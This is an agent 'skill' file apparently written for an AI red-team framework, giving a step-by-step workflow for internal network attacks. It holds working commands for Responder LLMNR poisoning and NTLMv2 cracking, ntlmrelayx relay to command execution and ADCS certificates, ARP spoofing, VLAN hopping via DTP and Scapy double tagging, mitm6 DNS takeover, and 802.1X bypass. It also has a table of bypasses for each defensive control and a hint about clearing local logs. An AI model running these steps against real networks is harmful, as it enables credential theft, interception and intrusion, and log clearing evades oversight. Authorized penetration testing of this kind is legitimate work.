---
name: offensive-network-attacks
description: 'Attacks Layer 2/3 network infrastructure during authorized internal
  penetration tests. Covers ARP spoofing and cache poisoning (Bettercap, arpspoof, Scapy
  gratuitous ARP), LLMNR/NBT-NS/mDNS poisoning with Responder and Inveigh for NTLMv2
  capture, DNS poisoning via rogue DHCP and cache injection, man-in-the-middle with SSL
  stripping and HSTS bypass, VLAN hopping (DTP trunk negotiation with Yersinia, 802.1Q
  double tagging), DHCP starvation and rogue DHCP server deployment, 802.1X/NAC bypass
  (MAC spoofing for MAB fallback, bridge insertion, certificate impersonation), and IPv6
  SLAAC/DHCPv6 abuse with mitm6 for DNS takeover and NTLM relay. Integrates passive
  sniffing (tcpdump, Wireshark, PCredz, net-creds) as the zero-noise starting point. Use
  when conducting internal network assessments, testing Layer 2/3 controls (DAI, DHCP
  snooping, port security, RA Guard), or positioning for NTLM relay from a network
  foothold. Activates for ARP spoofing, LLMNR poisoning, Responder, VLAN hopping, DHCP
  starvation, 802.1X bypass, mitm6, Bettercap, and network MITM.

  '
domain: cybersecurity
subdomain: network-security
tags:
- ARP-spoofing
- LLMNR-poisoning
- Responder
- VLAN-hopping
- DHCP-attack
- 802.1X-bypass
- mitm6
- Bettercap
- NTLM-relay
- ATT&CK-T1557
- ATT&CK-T1040
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1557.001
- T1557.002
- T1557.003
- T1040
- T1599
related_skills:
- offensive-lateral-movement
- offensive-evil-twin
- offensive-data-exfiltration
---
# Offensive: Network Attacks (Layer 2/3)

## When to Use

Use this skill when you have a wired or wireless foothold on an internal network and need to
intercept credentials, redirect traffic, or cross VLAN boundaries. Layer 2/3 protocols — ARP,
DHCP, broadcast name resolution, DTP, and IPv6 autoconfiguration — are unauthenticated by
default. You exploit that trust.

Priority order for most internal engagements:

1. **Passive sniffing** — zero noise, capture cleartext creds and map the network.
2. **LLMNR/NBT-NS poisoning** (Responder) — harvest NTLMv2 hashes from failed DNS lookups.
3. **NTLM relay** — relay captured hashes to hosts without SMB signing.
4. **ARP spoofing** — position for targeted MITM and credential interception.
5. **VLAN hopping** — reach segmented networks via DTP negotiation or double tagging.
6. **IPv6 abuse** (mitm6) — DNS takeover and NTLM relay on dual-stack networks.

**Authorization:** these attacks can disrupt network services. Confirm that active Layer 2
attacks (ARP spoof, DHCP starvation, VLAN hopping) are permitted. ARP spoofing can cause
connectivity loss; DHCP starvation exhausts the pool for legitimate clients.

## Prerequisites

- A wired or bridged connection on the target network segment.
- `Responder`, `Bettercap`, `impacket` (ntlmrelayx), `mitm6`.
- `tcpdump`, `Wireshark`, `PCredz` for passive sniffing.
- `yersinia` for DTP/STP/DHCP attacks; `Scapy` for custom packet crafting.
- IP forwarding enabled (`echo 1 > /proc/sys/net/ipv4/ip_forward`).

## The Network Impact Gate (read first — non-negotiable)

**Layer 2 attacks can cause denial of service. An ARP spoof that crashes the gateway, a DHCP
starvation that exhausts the pool, or a DTP trunk negotiation that destabilizes STP is
collateral damage, not a finding.**

**NOT a finding:**
- "We ARP spoofed the subnet" with no demonstrated credential interception or MITM — that is
  a technique, not an impact.
- DHCP starvation that caused a production outage — that is a DoS you inflicted, not a
  security assessment.
- Responder running with no captured hashes — the tool was active, but nothing happened.

**IS a finding:**
- NTLMv2 hashes captured via Responder and cracked to plaintext passwords.
- An NTLM relay that produced a SAM dump or ADCS certificate on a target without SMB signing.
- A MITM position that intercepted cleartext credentials (HTTP Basic, FTP, SMTP).
- A VLAN hop that reached a segmented network and accessed resources on it.

## Workflow

### Step 1 — Passive sniffing (zero noise)
```bash
sudo tcpdump -i eth0 -w capture.pcap -nn
sudo tcpdump -i eth0 -nn 'udp port 5355 or udp port 137 or udp port 5353'   # broadcast name resolution
python3 PCredz -f capture.pcap                # automated credential extraction
sudo python2 net-creds.py -i eth0             # real-time credential sniffer
```

### Step 2 — LLMNR/NBT-NS poisoning with Responder
```bash
sudo responder -I eth0 -A                     # analyze mode first — observe without poisoning
sudo responder -I eth0 -wrf                   # full poisoning: WPAD + LLMNR + NBT-NS
# Hashes land in /opt/Responder/logs/
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule   # crack NTLMv2
```
From a compromised Windows host, use Inveigh instead of dropping Linux tools:
```powershell
Inveigh.exe -FileOutput Y -NBNS Y -mDNS Y -HTTP Y -LLMNR Y
```

### Step 3 — NTLM relay (SMB signing disabled)
```bash
nxc smb 10.0.0.0/24 --gen-relay-list no-signing.txt
# Disable SMB/HTTP in Responder.conf — ntlmrelayx handles those protocols
impacket-ntlmrelayx -tf no-signing.txt -smb2support                      # SAM dump
impacket-ntlmrelayx -tf no-signing.txt -smb2support -c "whoami"          # command exec
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp \
    -smb2support --adcs --template DomainController                       # ADCS ESC8
```
Coerce authentication: PetitPotam, DFSCoerce, or PrinterBug trigger a machine to
authenticate to your listener.

### Step 4 — ARP spoofing for MITM
```bash
sudo bettercap -iface eth0
> set arp.spoof.targets 10.0.0.50
> set arp.spoof.fullduplex true
> arp.spoof on
> set net.sniff.verbose true
> net.sniff on
```
```bash
# Manual approach with arpspoof
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t 10.0.0.50 10.0.0.1    # tell victim you are the gateway
arpspoof -i eth0 -t 10.0.0.1 10.0.0.50    # tell gateway you are the victim
```

### Step 5 — VLAN hopping
```bash
# DTP trunk negotiation (Cisco dynamic auto/desirable ports)
sudo yersinia dtp -attack 1 -interface eth0
sudo modprobe 8021q
sudo vconfig add eth0 100
sudo ifconfig eth0.100 10.100.0.99 netmask 255.255.255.0 up
```
```python
# 802.1Q double tagging (unidirectional — works from the native VLAN)
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / Dot1Q(vlan=1) / Dot1Q(vlan=100) / IP(dst="10.100.0.50") / ICMP()
sendp(pkt, iface="eth0")
```

### Step 6 — IPv6 SLAAC/DHCPv6 abuse with mitm6
```bash
sudo mitm6 -d corp.local -i eth0                                    # DNS takeover via DHCPv6
impacket-ntlmrelayx -6 -t ldaps://dc01.corp.local --delegate-access # relay to LDAP
```
Most internal networks run dual-stack but lack IPv6 monitoring. Windows prefers IPv6 DNS
over IPv4, so advertising an IPv6 DNS server captures all name lookups.

### Step 7 — 802.1X/NAC bypass
```bash
# MAC spoofing for MAB fallback (printers/VoIP phones)
sudo tcpdump -i eth0 -e -c 100 | awk '{print $2}' | sort -u   # discover authorized MACs
sudo ip link set eth0 down
sudo ip link set eth0 address AA:BB:CC:DD:EE:FF
sudo ip link set eth0 up && sudo dhclient eth0

# Bridge insertion — share an authenticated device's port
sudo ip link add name br0 type bridge
sudo ip link set eth0 master br0    # to switch
sudo ip link set eth1 master br0    # to authenticated device
sudo ip link set br0 up
```

## Defender Controls Reference

| Control | What it blocks | Bypass |
|---------|---------------|--------|
| Dynamic ARP Inspection (DAI) | ARP cache poisoning | DHCP starvation + rogue DHCP or Layer 3 attacks |
| DHCP Snooping | Rogue DHCP, starvation | Bridge insertion, MAC spoofing of trusted device |
| Port Security | MAC flooding, starvation | Stay within max-MAC limit, spoof an authorized MAC |
| RA Guard | IPv6 router advertisement spoofing | Fragmented RA evasion (version-dependent) |
| SMB Signing (required) | NTLM relay to SMB targets | Relay to LDAP, HTTP, ADCS instead |
| Private VLANs | Same-VLAN host-to-host traffic | Proxy through the gateway (Layer 3 pivot) |

## Validation Gate (before reporting)

1. **What did you actually intercept or access?** Show cracked credentials, relayed SAM
   dumps, or data accessed on a VLAN-hopped segment. Running a tool is not a finding.
2. **What does the victim lose?** Credential compromise (specify which accounts), unauthorized
   network segment access, or cleartext data interception — state the impact class.
3. **Reproducible in scope?** The network topology, switch configuration, and target hosts
   are as documented. A second operator can reproduce from these steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **LLMNR/NBT-NS** | Broadcast name-resolution fallbacks Windows uses when DNS fails — unauthenticated |
| **NTLM relay** | Forwarding captured NTLM auth to a service the victim can access; blocked by SMB signing |
| **DTP** | Dynamic Trunking Protocol — Cisco auto-negotiation that can be abused to form a trunk |
| **Double tagging** | Sending 802.1Q frames with two VLAN tags; the switch strips the outer, delivering to the inner VLAN |
| **mitm6** | Tool that replies to DHCPv6 requests, setting the attacker as IPv6 DNS server |
| **DAI** | Dynamic ARP Inspection — validates ARP against the DHCP snooping binding table |

## Tools & Systems

- **Responder** — LLMNR/NBT-NS/mDNS poisoner and hash capturer
- **Inveigh** — Windows-native LLMNR/NBT-NS/mDNS poisoner (C# binary, avoids PS logging)
- **Bettercap** — ARP spoofing, HTTP proxy, SSL strip, network sniffing
- **mitm6** — IPv6 SLAAC/DHCPv6 abuse for DNS takeover
- **ntlmrelayx** (impacket) — NTLM relay to SMB, LDAP, HTTP, ADCS
- **yersinia** — DTP, STP, DHCP, CDP Layer 2 attack framework
- **PCredz / net-creds** — automated credential extraction from PCAP and live capture
- **Scapy** — custom packet crafting for double tagging, gratuitous ARP, RA spoofing

## Common Pitfalls

- **Running Responder without analyze mode first.** Poisoning a production network without
  understanding the broadcast traffic volume causes unnecessary disruption.
- **Forgetting to disable SMB/HTTP in Responder when using ntlmrelayx.** Both tools listen on
  the same ports — they conflict, and relay silently fails.
- **ARP spoofing the entire subnet.** Target specific hosts; subnet-wide spoofing overwhelms
  your NIC and causes visible connectivity issues.
- **Assuming DTP works on every switch.** Only Cisco switches with ports in dynamic
  auto/desirable mode are vulnerable. Non-Cisco or hardened ports reject DTP frames.
- **Ignoring IPv6 on "IPv4-only" networks.** Windows enables IPv6 by default. If RA Guard is
  not deployed, mitm6 works on nearly every Windows domain network.
- **Not checking for remote syslog.** ARP anomalies and DHCP violations may ship to a central
  SIEM before you can clear local logs.

## Related Skills & Chains

- **offensive-lateral-movement** — Responder hashes feed into pass-the-hash or NTLM relay for
  lateral movement across the network.
- **offensive-evil-twin** — wireless rogue AP is the wireless analog of these wired Layer 2/3
  attacks.
- **offensive-data-exfiltration** — a MITM position enables passive credential capture without
  explicit exfil tooling.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research on NTLM relay (Dirk-jan Mollema, 2018), Bettercap documentation, and MITRE ATT&CK
Adversary-in-the-Middle (T1557).*
